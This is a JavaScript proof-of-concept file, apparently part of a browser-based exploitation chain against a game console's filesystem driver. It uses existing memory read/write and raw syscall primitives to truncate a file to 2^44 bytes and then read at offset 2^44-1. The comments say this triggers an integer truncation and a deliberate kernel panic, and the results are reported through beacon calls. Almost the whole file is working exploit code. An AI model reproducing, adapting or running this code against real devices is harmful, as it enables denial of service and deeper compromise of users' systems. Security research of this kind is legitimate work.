// probe556 — PFS/DPFS2 P1b: the deliberate panic test (pread at 2^44−1).
//
// probe555 (run 1564) accepted ftruncate(fd, 2^44) and lseek(SEEK_END)
// returned 0x100000000000. This probe reads one byte at offset 2^44−1:
//   lbn = (2^44−1) >> 12 = 0xFFFFFFFF
//   dpfs2_get_blkno truncates to uint and incs -> 0
//   get_idblk_offset(0) -> KASSERT panic (0x80a04aae)
// If the mount is pfs/ppr_pfs, the pread returns 1/0/EIO and the console
// survives.
//
// THIS IS A KERNEL-PANIC EXPERIMENT. Rounds 0–1 (open + truncate + lseek) are
// emitted before round 2, so the size is recorded even if the pread panics.
// The p2_556 file is a throwaway; unlink runs only if the pread returns.
const P556_SYS = {
  open: 0x5,
  close: 0x6,
  unlink: 0xa,
  fstat: 0xbd,
  ftruncate: 0x1e0,
  lseek: 0x1de,
  pread: 0x1db,
};
const P556_PATH_ABS = '/user/system/webkit/webbrowser/p2_556';
const P556_PATH_REL = 'user/system/webkit/webbrowser/p2_556';
const P556_OFF = 0x0fffffffffff; // 2^44 - 1

let p556_abs = 0;
let p556_rel = 0;
let p556_st = 0;
let p556_buf = 0;
let p556_fd = -1;
let p556_path = 0;
let p556_ok = 0;

function p556_str(addr, s) {
  for (let i = 0; i < s.length; i++) write8(addr + i, s.charCodeAt(i));
  write8(addr + s.length, 0);
}

function poc_prepare() {
  p556_abs = malloc(0x80);
  p556_rel = malloc(0x80);
  p556_st = malloc(0x78);
  p556_buf = malloc(8);
  p556_str(p556_abs, P556_PATH_ABS);
  p556_str(p556_rel, P556_PATH_REL);
  for (let i = 0; i < 0x78; i++) write8(p556_st + i, 0xcc);
  write8(p556_buf, 0);
  globalThis.POC_ROUNDS = 3;
}

function poc_run() {
  const t = native_context.targets;
  const R = globalThis.POC_ROUND;
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  const S = (id, args, tag) => ({ rax: id, address: t.syscall_wrapper, args, tag });
  const O_CREAT_RDWR = 0x202;
  const MODE = 0x1a4;

  if (R === 0) return [
    S(P556_SYS.open, [p556_abs, O_CREAT_RDWR, MODE], 'open_abs'),
    S(P556_SYS.open, [p556_rel, O_CREAT_RDWR, MODE], 'open_rel'),
    ER,
  ];

  if (R === 1) {
    if (p556_fd < 0) return [ER];
    return [
      S(P556_SYS.ftruncate, [p556_fd, 0x100000000000], 'ftruncate_2p44'),
      S(P556_SYS.lseek, [p556_fd, 0, 2], 'lseek_end'),
      S(P556_SYS.fstat, [p556_fd, p556_st], 'fstat'),
      ER,
    ];
  }

  if (R === 2) {
    if (p556_fd < 0 || !p556_ok) return [ER];
    return [
      S(P556_SYS.pread, [p556_fd, p556_buf, 1, P556_OFF], 'pread_edge'),
      ER,
      S(P556_SYS.close, [p556_fd], 'close'),
      S(P556_SYS.unlink, [p556_path], 'unlink'),
    ];
  }
  return [ER];
}

function p556_num(x) {
  if (x === null || x === undefined) return -2;
  return Number(BigInt.asIntN(64, x));
}
function p556_hexnum(x) {
  const v = p556_num(x);
  if (v < 0) return String(v);
  return '0x' + v.toString(16);
}
function p556_errno(x) {
  try {
    const p = BigInt.asUintN(64, x);
    if (p < 0x800000000n || p >= 0x900000000n) return -1;
    return read_uint32(read_memory(Number(p), 4, 'p556e'), 0);
  } catch (e) {
    return -1;
  }
}

function poc_done() {
  const v = globalThis.POC_PREV;
  const R = globalThis.POC_ROUND;
  if (R === 0) {
    const a = p556_num(v[1]);
    const r = p556_num(v[2]);
    if (a >= 0) { p556_fd = a; p556_path = p556_abs; }
    else if (r >= 0) { p556_fd = r; p556_path = p556_rel; }
    else { p556_fd = -1; p556_path = 0; }
    beacon('P556O', `abs=${a}|rel=${r}|use=${p556_fd}|errno=${p556_errno(v[3])}`);
    return false;
  }
  if (R === 1) {
    if (p556_fd < 0) { beacon('P556T', 'nofd'); return false; }
    const trunc = p556_num(v[1]);
    const seek = p556_num(v[2]);
    p556_ok = trunc === 0 && seek === 0x100000000000 ? 1 : 0;
    beacon(
      'P556T',
      `trunc=${trunc}|lseek=${p556_hexnum(v[2])}|fstat=${p556_num(v[3])}` +
        `|errno=${p556_errno(v[4])}|ok=${p556_ok}`,
    );
    return false;
  }
  if (R === 2) {
    if (p556_fd < 0 || !p556_ok) { beacon('P556', 'skip'); return false; }
    beacon(
      'P556',
      `pread=${p556_num(v[1])}|errno=${p556_errno(v[2])}|close=${p556_num(v[3])}|unlink=${p556_num(v[4])}`,
    );
    return false;
  }
  return false;
}

function poc_finish() {}
